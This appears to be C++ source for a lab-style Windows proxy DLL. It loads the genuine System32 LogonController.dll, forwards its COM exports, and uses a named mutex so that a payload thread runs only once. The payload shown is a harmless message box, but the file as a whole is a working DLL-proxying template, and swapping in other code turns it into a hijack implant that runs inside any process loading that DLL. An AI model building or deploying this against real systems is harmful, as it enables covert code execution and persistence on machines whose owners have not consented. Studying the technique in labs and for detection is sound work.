#include <windows.h>

extern "C" FARPROC proxy_fns[3];

FARPROC proxy_fns[3] = { 0 };

static HMODULE realDll = NULL;

// Named mutex: first opener keeps the handle open forever (intentional leak).
// While any process still holds it, later loads see ERROR_ALREADY_EXISTS and skip.
static const char kPayloadMutexName[] = "Local\\AutoCOM_ProxyPayload_Once";

DWORD WINAPI LabThread(LPVOID)
{
    MessageBoxA(NULL, "Proxy DLL loaded successfully", "Proxy Lab", MB_OK);
    return 0;
}

static void TryRunPayloadOnce()
{
    HANDLE hMutex = CreateMutexA(NULL, FALSE, kPayloadMutexName);
    if (!hMutex)
    {
        return;
    }

    if (GetLastError() == ERROR_ALREADY_EXISTS)
    {
        CloseHandle(hMutex);
        return;
    }

    // Do not CloseHandle(hMutex): keep the mutex alive for this process lifetime.
    CreateThread(NULL, 0, LabThread, NULL, 0, NULL);
}

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved)
{
    if (reason == DLL_PROCESS_ATTACH)
    {
        DisableThreadLibraryCalls(hModule);

        realDll = LoadLibraryA("C:\\Windows\\System32\\LogonController.dll");

        if (!realDll)
        {
            return FALSE;
        }

        proxy_fns[0] = GetProcAddress(realDll, "DllCanUnloadNow");
        proxy_fns[1] = GetProcAddress(realDll, "DllGetActivationFactory");
        proxy_fns[2] = GetProcAddress(realDll, "DllGetClassObject");

        TryRunPayloadOnce();
    }

    if (reason == DLL_PROCESS_DETACH)
    {
        if (realDll)
        {
            FreeLibrary(realDll);
        }
    }

    return TRUE;
}
